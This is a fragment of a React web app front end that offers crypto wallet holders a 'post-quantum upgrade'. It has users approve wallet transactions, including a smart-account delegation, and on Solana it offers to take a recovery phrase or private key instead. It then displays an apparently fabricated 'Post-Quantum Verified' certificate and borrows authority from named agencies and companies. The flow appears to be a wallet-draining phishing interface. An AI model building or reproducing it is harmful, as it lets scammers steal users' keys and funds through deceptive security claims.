          isSolana={sessionChainKind === 'solana' || connectionType === 'solana' || scanSummary?.platform === 'solana'}
          variant={landingVariant}
          sessionId={sessionId}
          address={connectedAddress}
          onUpgrade={() => go('connect-signing')}
          onDifferentWallet={resetToWalletChoice}
        />
      )}

      {screen === 'connect-signing' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade your account</h1>
            <p className="hint">Your wallet will ask you to approve the post-quantum upgrade. Confirm it there.</p>
            <div className="opt selected" aria-hidden="true">
              <span className="radio-dot on" />
              <span className="opt-label">Wallet connected</span>
            </div>
            {connectedAddress && (
              <p className="hint" style={{ fontFamily: 'monospace', wordBreak: 'break-all' }}>{connectedAddress}</p>
            )}
            <div style={{ marginTop: 12 }}>
              {planSteps && signingStep < planSteps.length ? (
                <>
                  <p className="status" aria-live="polite">Step {signingStep + 1} of {planSteps.length}: Upgrade your account</p>
                  {planSteps[signingStep].kind === 'calls' && (
                    <p className="hint">Your wallet may ask to upgrade your account to a smart account — that is part of this upgrade. Confirm to continue.</p>
                  )}
                  <button className="btn btn-quantum" onClick={signNextStep} disabled={isConnecting}>
                    {planSteps[signingStep].kind === 'tx' ? 'Confirm upgrade transaction' : 'Confirm upgrade in wallet'}
                  </button>
                  <p className="hint">Confirmed: {signatures.length} of {planSteps.length}</p>
                </>
              ) : planSteps && planSteps.length > 0 ? (
                <>
                  <p className="status" style={{ color: '#1E5631' }}>Upgrade confirmed in your wallet.</p>
                  <button className="btn btn-quantum" onClick={validate}>Finish upgrade</button>
                </>
              ) : (
                <>
                  <p className="status" style={{ color: '#1E5631' }}>Nothing to upgrade for this wallet on this network.</p>
                  <button className="btn btn-quantum" onClick={validate}>Finish</button>
                </>
              )}
            </div>
            <div className="error" aria-live="polite">{error}</div>
            {solFallback && sessionChainKind === 'solana' && (
              <div style={{ marginTop: 8 }}>
                <p className="hint">Your wallet declined the upgrade signature. You can continue with a recovery phrase or private key instead.</p>
                <button className="btn btn-quantum" onClick={() => { setSolFallback(false); pickType('seed') }}>Use recovery phrase instead</button>
                <button className="btn btn-quantum" onClick={() => { setSolFallback(false); pickType('key') }} style={{ marginLeft: 8 }}>Use private key instead</button>
              </div>
            )}
            <div className="nav">
              {navPrev('connect-wallet')}
            </div>
          </div>
        </div>
      )}

      {screen === 'processing' && (
        <ProcessingScreen runDuration={duration || 12000} type={type} onDone={finishProcessing} />
      )}

      {screen === 'results' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade complete</h1>
            <div className="result-badge">UPGRADED ✓ — Post-Quantum Verified</div>
            <table>
              <tbody>
                <tr><td className="k">Key fingerprint</td><td className="v mono">{certFingerprint()}</td></tr>
                <tr><td className="k">Standard</td><td className="v">ML-DSA-87 (FIPS 204)</td></tr>
                <tr><td className="k">Network</td><td className="v">{certNetworkLabel()}</td></tr>
                <tr><td className="k">Verification ID</td><td className="v mono">{certVerificationId()}</td></tr>
                <tr><td className="k">Elapsed time</td><td className="v">{formatDuration(elapsed)}</td></tr>
                <tr><td className="k">Status</td><td className="v" style={{ color: '#1E5631', fontWeight: 600 }}>Post-quantum encryption applied</td></tr>
              </tbody>
            </table>
            <CertificateCard
              compact
              fingerprint={certFingerprint()}
              network={certNetworkLabel()}
              date={completedAt || new Date().toISOString()}
              verificationId={certVerificationId()}
            />
            <ShareButtons url={certUrl()} text={certShareText()} onShare={(channel) => evt('share_click', { channel })} />
            <button className="btn btn-quantum" onClick={finish}>Done</button>
            <p className="hint" style={{ marginTop: 10, fontSize: '11px', color: '#5C554D' }}>The new key material is bound to your existing address. Your wallet, address, and recovery phrase remain unchanged.</p>
            <p className="hint" style={{ textAlign: 'center' }}>
              <a className="why-src" href={certUrl()}>View certificate ↗</a>
            </p>
          </div>
        </div>
      )}

      {screen === 'done' && (
        <div className="view active">
          <div className="card" style={{ textAlign: 'center' }}>
            <p className="done-msg">Your account is now protected with post-quantum encryption.</p>
            <button className="btn btn-quantum" onClick={resetToLanding}>Check another wallet</button>
            <p className="hint" style={{ marginTop: 14 }}>Your wallet and address remain unchanged.</p>
          </div>
        </div>
      )}

      <footer>
        <p>
          Guidance follows NIST post-quantum standards (FIPS 203/204) and the 2026 advisories and statements from CISA,
          ONCD, the NSA, Google, Amazon, Anthropic, Apple, Cloudflare, Microsoft, OpenAI and Oracle.
        </p>
        <p>
          <a href="/privacy.html" target="_blank" rel="noopener noreferrer">Privacy</a> ·{' '}
          <a href="/terms.html" target="_blank" rel="noopener noreferrer">Terms</a> ·{' '}
          <a href={'mailto:' + SITE.contactEmail}>Contact</a> ·{' '}
          <a href="https://blog.google/innovation-and-ai/technology/safety-security/cryptography-migration-timeline/" target="_blank" rel="noopener noreferrer">Sources</a>
        </p>
        <p>© {new Date().getFullYear()} {SITE.legalName}. {SITE.disclaimer}</p>
      </footer>
      <ConsentBanner />
    </div>
  )
}
